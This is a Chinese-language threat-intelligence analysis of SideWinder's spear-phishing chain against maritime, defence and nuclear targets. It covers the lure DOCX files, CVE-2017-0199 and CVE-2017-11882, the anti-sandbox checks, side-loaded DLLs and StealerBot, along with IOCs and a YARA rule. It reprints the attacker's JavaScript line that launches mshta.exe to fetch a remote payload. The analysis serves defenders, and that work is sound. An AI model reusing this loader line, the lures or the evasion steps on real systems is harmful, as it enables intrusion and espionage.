# [APT] SideWinder 南亚海事国防与核能DOCX远程模板注入RTF漏洞链

* **攻击类型**：APT 定向鱼叉式网络钓鱼与文档漏洞链利用（高焦虑/权威机构仿冒视觉诱饵 DOCX + 零宏 OOXML 远程模板注入 `CVE-2017-0199` + 恶意 RTF 公式编辑器漏洞 `CVE-2017-11882` + 内存 Shellcode/双阶段混淆 JS + 白程序 DLL 侧加载 `Backdoor Loader` 内存植入 `StealerBot`）
* **活跃时间与地区**：2012 年起持续活跃，2024 年 6 月至 2025 年 12 月集中披露 · 南亚（巴基斯坦、孟加拉国、斯里兰卡、尼泊尔、马尔代夫、阿富汗、印度）、东南亚（柬埔寨、印尼、缅甸、菲律宾、越南）、中东与北非（埃及、吉布提、阿联酋、沙特阿拉伯、阿尔及利亚、土耳其）以及中国、奥地利、保加利亚、莫桑比克、卢旺达、乌干达的外交、海事港口、物流与核能机构 · 安全软件检出后往往在 **5 小时内**即生成新变种，核心防御进程字典内置 **137 个**安全软件进程名
* **涉事软件与样本**：
  * **诱饵文档与 RTF 漏洞样本**：`INVESTIGATION_OF_SEXUAL_HARASSMENT.docx`（SHA-256: `9572312a12605c6a6ea6447af6fc063f4196aeba523ed38ce2c5ff51c33d4831`，1.44 MB / `1,507,994` 字节，2024-06-13 创建）、`File.rtf`（SHA-256: `142c6a4c7e9efbf6f3176df3ff218449bb4f7b2a69d60060e6339f1c3cc95d93`，17.72 KB / `18,141` 字节，2024-06-22 创建）；Arctic Wolf 披露的其余关联样本 SHA-256：`b72ac58d599e6e1080251b1ac45a521b33c08d7d129828a4e82a7095e9f93e53`、`ceb93ee3093dbf1a49918ede81055018d9c0f0945a97f904a16951010cfbce61`、`512a83f1a6c404cb0ba679c7a2f3aa782bb5e17840d31a034de233f7500a6cb9`、`006e5fe0c01712391c54319a9d1579d7208f3cfa9f49fe56a14d93f0d0e8928b`、`613068422c214b944c7b2e3fb60412ed99d35c9e18d53d45b16965c5a36f734a`、`9ce32ce5e2b70fec7f749e7868d89a4e3e739fed9c75cd6c4ec6eafde4c3711a`、`e21396bf5f9936310b4f53273db330a9620d78c1c744277b0e9126f0afdbc29d`；Securelist 披露的 Office 文档 MD5：`e9726519487ba9e4e5589a8a5ec2f933`、`d36a67468d01c4cb789cd6794fb8bc70`、`313f9bbe6dac3edc09fe9ac081950673`、`bd8043127abe3f5cfa61bd2174f54c60`、`e0bce049c71bc81afe172cd30be4d2b7`、`872c2ddf6467b1220ee83dca0e118214`、`3d9961991e7ae6ad2bae09c475a1bce8`、`a694ccdb82b061c26c35f612d68ed1c2`、`f42ba43f7328cbc9ce85b2482809ff1c`
  * **恶意家族与侧加载组件**：`SideWinder`（别名 `Razor Tiger`、`Rattlesnake`、`T-APT-04`）、下载模块 `app.dll`（Downloader Module）、安装模块 `Module Installer`、后门加载器 `Backdoor Loader`（MD5: `0216ffc6fb679bdf4ea6ee7051213c1e`、`433480f7d8642076a8b3793948da5efe`；借合法签名应用侧加载伪装 DLL 名 `propsys.dll`、`vsstrace.dll`、`JetCfg.dll`、`policymanager.dll`、`winmm.dll`、`xmllite.dll`、`dcntel.dll`、`UxTheme.dll`）及私有内存间谍植入体 `StealerBot`
  * **仿冒域、模板投递 URL 与 C2 基础设施**：一阶段仿冒域 `paknavy[.]dgps-govtpk[.]com`、`dgps-govtpk[.]com`、`paknavy-govpk[.]com`、`paknavy[.]store`、`session-out[.]com`、`mora[.]pdfadobe[.]com`、`depo-govpk[.]com`、`portdedjibouti[.]live`、`modpak[.]info`、`pmd-office[.]info`、`defencearmy[.]pro`、`document-viewer[.]info`、`pncert[.]info`、`mod-kh[.]info`；二阶段 C2 使用原 Tor 节点 IP `91[.]223.208[.]175` 及 `mods[.]email` 仿冒多国军政子域（`mailafdgovbd[.]mods[.]email`、`mailarmymilbd[.]mods[.]email`、`mailarmylk[.]mods[.]email`、`mailmofagovmm[.]mods[.]email`、`mailmofagovnp[.]mods[.]email`、`mailnepalarmymil[.]mods[.]email`、`mailnepalarmymilnp[.]mods[.]email`、`mailmofagovmv[.]mods[.]email`、`mailforegngovmv[.]mods[.]email`）；典型投递 URL：`hxxp://investigation04[.]session-out[.]com/fbd901_harassment/doc[.]rtf`、`hxxps://reports[.]dgps-govtpk[.]com/63645534-case/doc[.]rtf`、`hxxps://salary-cutting[.]session-out[.]com/37656199_notice/doc[.]rtf`、`hxxps://heatwave[.]paknavy[.]store/pn/510426/doc.rtf`、`hxxps://mora[.]pdfadobe[.]com/d8149d32/mora/doc.rtf`、`hxxps://dgtk.depo-govpk[.]com/19263687/trui`
  * **关联本地实样**：
    * `SideWinder_(Rattlesnake)`（2025-02-05 DOCX）：SHA-256 `15cf5271c7b9b8ad22c4c96bc8674d9835e8d419fc1a6077f3b59fbd7e59d112`（本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SideWinder_(Rattlesnake)_15cf5271c7b9b8ad.docx`）
    * `SideWinder-MOI-RemoteTemplate-DOCX`（2025-06-22）：SHA-256 `d3fb61c0211bd379bf80f15cf072fdbc1187fe95546fdfcfcbdf8918004f05e2`（本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SideWinder-MOI-RemoteTemplate-DO_d3fb61c0211bd379.doc`）
    * `SideWinder-PMO-RemoteTemplate-DOCX`（2025-10-27）：SHA-256 `99ed9f44a02a3549d60c58233f793622319ed4d08d2c1c8d6fd17fcb06afa8c0`（本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SideWinder-PMO-RemoteTemplate-DO_99ed9f44a02a3549.doc`）
    * `SideWinder-RemoteTemplate-DOCX`（2025-12-11）：SHA-256 `30be03d9709a15d677b7692855993f1ef3708d568c27c293cc2f02295ce99c4b`（本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SideWinder-RemoteTemplate-DOCX_30be03d9709a15d6.doc`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（仿冒海军、港务局、核能机构及高焦虑人事通告鱼叉投递）

* **行为序列与强迫交互**：
  1. 印度背景老牌国家级 APT 组织 SideWinder（活跃于 2012 年至今）长期针对巴基斯坦、斯里兰卡、中国、尼泊尔的军政外交目标开展鱼叉攻击，2024 年起将攻击版图大幅扩展至印度洋与地中海沿岸的港口、海事基础设施与物流企业（如年初集中打击吉布提，随后重点转向埃及亚历山大港、红海港务局及东南亚港口），并出现专门针对南亚核电站与核能机构的定向渗透。
  2. 攻击者向目标人员发送附带看似无害且不含 VBA 宏的 `.docx` 附件的鱼叉邮件。为逼真伪装目标所在单位内部公文，攻击者在文档视觉设计上盗用官方徽标与机构名称（如埃及红海港务局 Red Sea Port Authority、亚历山大港、巴基斯坦海军等），并以**极易引发员工恐慌或高度关切的高情绪张力标题及加粗正文**迫使收件人立即打开：
     * **性骚扰调查威慑诱饵**：文件 `INVESTIGATION_OF_SEXUAL_HARASSMENT.docx`（2024-06-13 创建，1.44 MB），正文中频现“严重性质”“起诉”“违法”等重词并催促收件人立即详读调查报告；
     * **裁员与降薪恐吓诱饵**：冒用埃及红海港务局官方徽标的 `EMPLOYEE TERMINATION AND SALARY CUT NOTICE`（裁员与降薪通知），刻意加粗“耗尽绝大部分财务储备”“严重关切”“终止雇佣”等字眼，令员工因担忧饭碗而在高度焦虑中忽略异常弹窗或风扇啸叫；
     * **核能、外交及跨年政务公文诱饵**：投递涉及核电站与核能管理机构、外交决策、斯里兰卡僧伽罗语公文以及少量通用生活主题（保加利亚租车、购买车库意向、3D 动作冒险游戏 `"Galactic Odyssey"` 自由职业开发邀约）的 DOCX 文档；2025 年本地实样则覆盖巴基斯坦内政部新框架通告、巴基斯坦总理办公室“数字巴基斯坦愿景”及巴基斯坦联邦通信部新省划设简报等主题。

![阶段 1 实景（报告原图）：Kaspersky 披露的 2024 年 SideWinder 针对海事与物流行业攻击目标分布图（埃及、阿联酋、吉布提、孟加拉国、柬埔寨、越南）](../assets/report_screenshots/p5_apt/securelist-com-9b249e18f7_e208f26d.png)

* **真实诱骗原话 / 界面文案**：

> **【Arctic Wolf 披露的性骚扰调查诱饵文件文案（英文原文与中文直译）】**
> * `"INVESTIGATION_OF_SEXUAL_HARASSMENT.docx"`（文件名：性骚扰调查）
> * `"grave seriousness"`（极其严重的性质）、`"prosecution"`（起诉）、`"breaking the law"`（违法行为）
> * `"read the investigation report carefully and thoroughly"`（请仔细并彻底阅读该调查报告）
>
> **【Arctic Wolf 披露的红海港务局裁员降薪通知诱饵文案（英文原文与中文直译）】**
> * `"EMPLOYEE TERMINATION AND SALARY CUT NOTICE"`（标题：员工解雇与降薪通知）
> * `"depleted most of our financial reserves,"`（已耗尽我们绝大部分财务储备，）、`"serious concern,"`（严重关切，）、`"terminate employment"`（终止雇佣）
>
> **【Securelist 披露的通用诱饵主题（英文原文与中文直译）】**
> * `"Galactic Odyssey"`（虚构 3D 动作冒险游戏《银河奥德赛》自由职业开发者招聘诱饵）

#### 阶段 2：打开文档触发零宏远程模板注入（`CVE-2017-0199`）

* **行为序列与强迫交互**：
  1. 由于 `.docx` 文档本身不含 VBA 宏代码，极易绕过企业邮件网关的常规宏检查并获得较低的初始查杀率。
  2. 当受害者在受影响版本的 Microsoft Office Word 或 WordPad 中打开或预览该 `.docx` 文档时，Word 会自动解析文档 OOXML 关系或正文 OLE 对象中的纯文本外部模板地址，静默向攻击者控制的服务器发起 HTTPS 请求拉取远端 `.rtf` 模板文件（如 `File.rtf`、`Profile.rtf`、`Fontlayer.rtf`、`Font_Updates.rtf`）。
  3. 攻击者服务器侧部署了地理围栏（Geofence）防御机制：若请求来自目标区域之外或安全分析沙箱环境，服务器仅返回一个 8 字节的空 RTF 占位文件，从而隐藏真实的第二阶段漏洞载荷。
* **真实诱骗原话 / 界面文案**：

> **【Securelist 对远程模板注入交互的描述原话（英文原文与中文直译）】**
> * `"The attacker sends spear-phishing emails with a DOCX file attached. The document uses the remote template injection technique to download an RTF file stored on a remote server controlled by the attacker."`（攻击者发送附带 DOCX 文件的鱼叉钓鱼邮件。该文档利用远程模板注入技术下载存储在攻击者控制服务器上的 RTF 文件。）

#### 阶段 3：RTF 漏洞利用（`CVE-2017-11882`）与反沙箱内存脚本解码

* **行为序列与强迫交互**：
  1. 当目标主机处于地理围栏允许范围内时，Word 自动下载并渲染恶意 RTF 模板（如 `File.rtf`，17.72 KB），直接触发 Microsoft Office 公式编辑器漏洞（`CVE-2017-11882`）并在内存中执行更新版 Shellcode。
  2. Shellcode 首先执行多层反沙箱与反分析校验：
     * 调用 `GlobalMemoryStatusEx` 检查主机物理内存容量；
     * 在 Arctic Wolf 观测的变体中校验处理器类型，仅当 CPU 为真实 Intel 或 AMD 处理器时才继续执行；
     * 尝试加载 `nlssorting.dll` 库，若加载成功则立即中止执行以躲避分析环境。
  3. 校验通过后，Shellcode 解密并执行一段内嵌的短小 JavaScript 代码，调用 `mshtml.RunHTMLApplication` 启动系统自带工具 `mshta.exe`（如 `mshta.exe https://dgtk.depo-govpk[.]com/19263687/trui`）向远端请求加密的 HTA 载荷。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体界面弹窗文案（漏洞利用全程在 Word 后台静默完成）。

#### 阶段 4：双阶段 JS 加载器、137 项安全进程探测与侧加载 `StealerBot` 窃密

* **行为序列与强迫交互**：
  1. 远程 HTA 文件内嵌两阶段重度混淆的 JavaScript 加载器：
     * **第一阶段 JS**：通过替换算法还原编码字符串，再次检查内存是否小于 950 MB（低于则退出）；
     * **第二阶段 JS**：枚举 `Windows%\Microsoft.NET\Framework\` 子目录确认本地 `.NET` 框架版本并配置环境变量 `COMPLUS_Version`，随后解码并内存加载以 Base64 编码的 .NET 序列化流形式嵌入的 `Downloader Module`（`app.dll`）。
  2. `app.dll` 执行精细化的安全软件侦察：先将系统运行进程名与内置包含 **137 个**常见安全产品进程名的字典逐一比对；仅当未检测到卡巴斯基进程运行时，才进一步执行 WMI 查询获取已安装杀毒软件名称及 `productState` 状态码，随后回连下载 `Module Installer`。
  3. 最终安装 `Backdoor Loader`：利用合法且带有效数字签名的系统/第三方可执行程序，以 DLL 侧加载方式加载恶意 DLL（早期常命名为 `propsys.dll`、`vsstrace.dll`，2024 下半年扩展为 `JetCfg.dll`、`policymanager.dll`、`winmm.dll`、`xmllite.dll`、`dcntel.dll`、`UxTheme.dll` 等；采用控制流平坦化等强混淆或无混淆 C++ 定制路径版 `C:\Users\[REDACTED]\AppData\Roaming\valgrind\...`），最终在内存中释放并运行 SideWinder 私有后渗透间谍工具集 **`StealerBot`**，持续窃取海事港口、核能、国防与外交涉密情报。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

1. **RTF Shellcode 触发 `mshta.exe` 的嵌入式 JavaScript 代码（Securelist 披露原文）**：
   ```javascript
   javascript:eval("var gShZVnyR = new ActiveXObject('WScript.Shell');gShZVnyR.Run('mshta.exe https://dgtk.depo-govpk[.]com/19263687/trui',0);window.close();")
   ```
2. **Arctic Wolf 披露的定向 YARA 检测规则（`Targeted_SideWinder_Files`）**：
   ```yara
   rule Targeted_SideWinder_Files
   {
   meta:
       description = "Rule detecting maldoc used for targeting Egypt and Pakistan"
       author = "The Arctic Wolf Labs team"
       distribution = "TLP:WHITE"
       date = "2024-07-18"
       version = "1.0"
       last_modified = "2024-07-18"

   strings:
      $a1 = "BA36646F1D81C20659D6"
      $a2 = {30 32 30 32 30 32 30 37 37 36 38 36 39 36 43 36 35 32
             30 32 38 36 35 32 45 36 31 37 34 34 35 36 45 36 34 32
             38 32 39 32 30 33 44 33 44 32 30 36 36 36 31 36 43 37
             33 36 35 32 39 32 30 37 42 30}
      $a3 = {4D 53 52 70 CE CF 03 0A 94 84 54 16 A4 DA 2A 65 E6 26
             A6 A7 EA 57 E8 82 64 F4 ED 00 50 4B 03 04 14 00 00 00 08}
      $a4 = {62 54 4C B1 F0 B9 E6 E0 44 33 69 8E 85 BF B5 34 27 8B
             9B DC 5F 06 58 9C 01 1E 9C B8 0C 71 DF 23}

   condition:
      filesize < 5000KB and any of ($a*)
   }
   ```
3. **关联本地在野 DOCX/OOXML 实样静态核验记录**：
   * **`15cf5271`（2025-02-05，1,965,243 字节）**：OOXML DOCX 容器实测含 20 个 ZIP 条目，零宏设计；外部情报记录其 `word/_rels/document.xml.rels` 外链仿冒网易邮箱的域名 `hxxps://gso2[.]mail163[.]info/23308998/NewAppointment/Profile[.]rtf`。
   * **`d3fb61c0`（2025-06-22，15,990 字节）**：文件头魔数为 `PK` 开头的 OOXML 容器（16 个 ZIP 条目，落盘扩展名 `.doc`），情报关联巴基斯坦内政部公文诱饵 `110,Ministry of Interior, New framework.docx` 及外链 `hxxps://interior-gov-pk[.]mail-govt[.]org/21922122/Profile[.]rtf`。
   * **`99ed9f44`（2025-10-27，41,143 字节）**：魔数 `50 4b 03 04` 的 OOXML 容器（19 个 ZIP 条目，落盘扩展名 `.doc`），情报关联巴基斯坦总理府诱饵 `Digital Pakistan vision.docx` 及外链 `hxxps://pmo-gov-pk[.]snagdrive[.]com/17441/1/38669/2/32/0/0/m/files-8e4de920/Font_Updates[.]rtf`。
   * **`30be03d9`（2025-12-11，15,933 字节）**：魔数 `50 4b 03 04` 的 OOXML 容器（18 个 ZIP 条目，落盘扩展名 `.doc`），情报关联巴基斯坦联邦通信部新省划设简报 `Brief National Initiative for New Provinces.docx` 及外链 `hxxps://www-communications-gov-pk[.]fetchdrive[.]org/17726/1/2573/2/32/0/0/m/files-f1f41bb3/Fontlayer[.]rtf`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [SideWinder targets the maritime and nuclear sectors with an updated toolset - Securelist](https://securelist.com/sidewinder-apt-updates-its-toolset-and-targets-nuclear-sector/115847)
  * [SideWinder Utilizes New Infrastructure to Target Ports and Maritime Facilities - Arctic Wolf](https://arcticwolf.com/resources/blog/sidewinder-targets-ports-and-maritime-facilities-in-the-mediterranean-sea)
* **真实下载样本**（来源池：MalwareBazaar）：
  * `SideWinder_(Rattlesnake)` | SHA-256: `15cf5271c7b9b8ad22c4c96bc8674d9835e8d419fc1a6077f3b59fbd7e59d112` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/SideWinder_(Rattlesnake)_15cf5271c7b9_15cf5271c7b9b8ad22c4c96bc8674d9835e8d419fc1a6077f3b59fbd7e59d112.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SideWinder_(Rattlesnake)_15cf5271c7b9b8ad.docx`
  * `SideWinder-MOI-RemoteTemplate-DOCX` | SHA-256: `d3fb61c0211bd379bf80f15cf072fdbc1187fe95546fdfcfcbdf8918004f05e2` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/SideWinder-MOI-RemoteTemplate-DO_d3fb61c0211b_d3fb61c0211bd379bf80f15cf072fdbc1187fe95546fdfcfcbdf8918004f05e2.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SideWinder-MOI-RemoteTemplate-DO_d3fb61c0211bd379.doc`
  * `SideWinder-PMO-RemoteTemplate-DOCX` | SHA-256: `99ed9f44a02a3549d60c58233f793622319ed4d08d2c1c8d6fd17fcb06afa8c0` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/SideWinder-PMO-RemoteTemplate-DO_99ed9f44a02a_99ed9f44a02a3549d60c58233f793622319ed4d08d2c1c8d6fd17fcb06afa8c0.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SideWinder-PMO-RemoteTemplate-DO_99ed9f44a02a3549.doc`
  * `SideWinder-RemoteTemplate-DOCX` | SHA-256: `30be03d9709a15d677b7692855993f1ef3708d568c27c293cc2f02295ce99c4b` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/SideWinder-RemoteTemplate-DOCX_30be03d9709a_30be03d9709a15d677b7692855993f1ef3708d568c27c293cc2f02295ce99c4b.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SideWinder-RemoteTemplate-DOCX_30be03d9709a15d6.doc`
